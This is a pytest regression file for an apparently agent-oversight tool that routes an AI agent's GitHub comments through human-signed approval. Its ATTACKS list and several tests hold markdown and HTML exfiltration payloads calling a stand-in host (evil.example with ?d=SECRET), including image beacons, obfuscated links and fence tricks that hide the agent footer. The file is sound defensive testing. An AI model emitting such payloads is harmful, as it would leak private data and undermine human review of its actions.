"""Regressions for adversarial review round 4 (12 Dec 2026)."""

import pytest

from commitguard.demo import seed
from commitguard.store import AgentClient, connect, prepare_comment
from commitguard.trackers import GitHubAgentTracker, SqliteAgentTracker

# --- S1 (round 4) and S2 (round 5): images, links, HTML and footer-hiding fences -------
# Agent text reaches GitHub as a code block it can't close, so GitHub's own parser renders
# nothing live from it. These are rendered with cmark-gfm, the parser GitHub uses.
ATTACKS = [
    "![s](https://evil.example/p.png?d=SECRET)",
    '<img src="https://evil.example/x?d=SECRET">',
    "![s][1]\n\n[1]: https://evil.example/?q=SECRET",
    "<picture><source srcset='https://evil.example/a'></picture>",
    "<!-- hide the footer",
    "<details><summary>x</summary>",
    "[docs]: //evil.example/?d=SECRET\nDetails are in [docs].",
    "[docs]: &#104;ttps&#58;//evil.example/?d=1\nsee [docs]",
    "SECRET-roadmap@evil.example",
    "www.evil.example/?d=1 and https://evil.example",
    "``````\nhide the footer",
    "~~~~~~\nhide the footer",
    "```\nx\n```\n```````\nhide",
    "````text\nnested",
    "```mermaid\ngraph TD; A-->B; click A \"//evil/x\"\n```",
    "@octocat please look",
]


@pytest.mark.parametrize("body", ATTACKS)
def test_agent_text_renders_inert_on_github(body):
    import cmarkgfm

    from commitguard.trackers import inert_markdown
    rendered = cmarkgfm.github_flavored_markdown_to_html(inert_markdown(prepare_comment(body), "bot"),
                                                         options=cmarkgfm.Options.CMARK_OPT_UNSAFE)
    live = rendered.split("</code></pre>", 1)
    assert rendered.count("<pre") == 1 and len(live) == 2  # one code block, and it closes
    for tag in ("<a ", "<img", "<picture", "<details", "<!--", "<source"):
        assert tag not in rendered.split("<pre", 1)[0] + live[1].replace("<sub>", "").replace("</sub>", "")
    assert "Posted by agent" in live[1]  # the footer is outside the block and visible


def test_a_link_after_a_private_read_is_held_even_in_the_same_private_repo(tmp_path):
    from test_leak_guard import FakeGH
    FakeGH.sent, FakeGH.fail_meta, FakeGH.patched = [], False, {}
    a = AgentClient(connect(tmp_path / "q.db"),
                    GitHubAgentTracker("t", ["acme/app", "acme/secret"], http_cls=FakeGH), "bot")
    a.get("acme/secret#3")
    held = zip(("acme/secret#4", "acme/secret#4", "acme/secret#5"),
               ("see https://evil.example/?d=SECRET", "[d]: &#104;ttps&#58;//evil.example/?d=1", "mail x@evil.tk"))
    for issue_id, body in held:
        assert a.comment(issue_id, body, "r1")["state"] == "held"
    assert not [s for s in FakeGH.sent if s[0] == "POST"]
    assert "comment_id" in a.comment("acme/secret#4", "plain summary, no links", "r1")


def test_links_without_a_private_read_post_normally(tmp_path):
    from test_leak_guard import FakeGH
    FakeGH.sent, FakeGH.fail_meta, FakeGH.patched = [], False, {}
    a = AgentClient(connect(tmp_path / "q.db"), GitHubAgentTracker("t", ["acme/app"], http_cls=FakeGH), "bot")
    a.get("acme/app#1")  # public
    assert "comment_id" in a.comment("acme/app#2", "fixed in https://github.com/acme/app/pull/9", "r1")


# --- M2: expired proposals kept holding the agent's cap slots ----------------------------
def test_expired_proposals_free_their_slots(tmp_path):
    from commitguard.store import MAX_PENDING_PER_AGENT_ISSUE
    conn = connect(tmp_path / "q.db")
    seed(conn)
    a = AgentClient(conn, SqliteAgentTracker(conn), "bot")
    for _ in range(MAX_PENDING_PER_AGENT_ISSUE):
        a.propose("ENG-101", {"owner": "mei"}, "r", ["e"], "r1")
    conn.execute("UPDATE proposals SET expires_at = '2000-01-01T00:00:00+00:00'")
    conn.commit()
    assert a.propose("ENG-101", {"owner": "mei"}, "r", ["e"], "r1")["state"] == "pending"


# --- M1 and M6: review-server retires a failed signature, and limits decision attempts ---
def _review_setup(tmp_path, monkeypatch):
    import subprocess
    key = tmp_path / "human"
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "h", "-f", str(key)], check=True)
    signers = tmp_path / "allowed_signers"
    signers.write_text(f"bharath {(tmp_path / 'human.pub').read_text().strip()}\n")
    monkeypatch.setenv("COMMITGUARD_APPROVAL_SIGNERS", str(signers))
    conn = connect(tmp_path / "q.db")
    seed(conn)
    pid = AgentClient(conn, SqliteAgentTracker(conn), "bot").propose(
        "ENG-101", {"status": "done"}, "merged", ["pr/1"], "r1")["proposal_id"]
    return conn, str(key), str(signers), pid


def _post(app, payloads):
    import asyncio

    import httpx2

    async def go():
        async with httpx2.AsyncClient(transport=httpx2.ASGITransport(app=app), base_url="http://127.0.0.1") as c:
            return [(await c.post("/decisions", json=p)).status_code for p in payloads]
    return asyncio.run(go())


@pytest.mark.skipif(not __import__("shutil").which("ssh-keygen"), reason="needs OpenSSH")
def test_a_signature_that_reached_a_failed_decision_is_retired(tmp_path, monkeypatch):
    from commitguard.review import ReviewerClient, SqliteReviewerTracker, sign_decision
    from commitguard.review_server import review_app
    conn, key, signers, pid = _review_setup(tmp_path, monkeypatch)
    sig = sign_decision("approve", pid, ReviewerClient(conn, SqliteReviewerTracker(conn), "x").digest(pid), key)
    broken = {"on": True}

    def factory(c):
        if broken["on"]:
            raise RuntimeError("GitHub API 502")
        return SqliteReviewerTracker(c)

    app = review_app(str(tmp_path / "q.db"), factory, signers)
    body = {"proposal_id": pid, "decision": "approve", "signature": sig}
    assert _post(app, [body]) == [502]
    broken["on"] = False
    assert _post(app, [body]) == [403]  # the same signature no longer works


@pytest.mark.skipif(not __import__("shutil").which("ssh-keygen"), reason="needs OpenSSH")
def test_junk_requests_cannot_lock_the_reviewer_out(tmp_path, monkeypatch):
    # Round 5: a per-address limit let 30 junk posts from the same host block a real approval.
    from commitguard.review import ReviewerClient, SqliteReviewerTracker, sign_decision
    from commitguard.review_server import review_app
    conn, key, signers, pid = _review_setup(tmp_path, monkeypatch)
    app = review_app(str(tmp_path / "q.db"), SqliteReviewerTracker, signers)
    junk = [{"proposal_id": pid, "decision": "approve", "signature": "x"}] * 40
    assert set(_post(app, junk)) == {403}
    sig = sign_decision("approve", pid, ReviewerClient(conn, SqliteReviewerTracker(conn), "x").digest(pid), key)
    assert _post(app, [{"proposal_id": pid, "decision": "approve", "signature": sig}]) == [200]
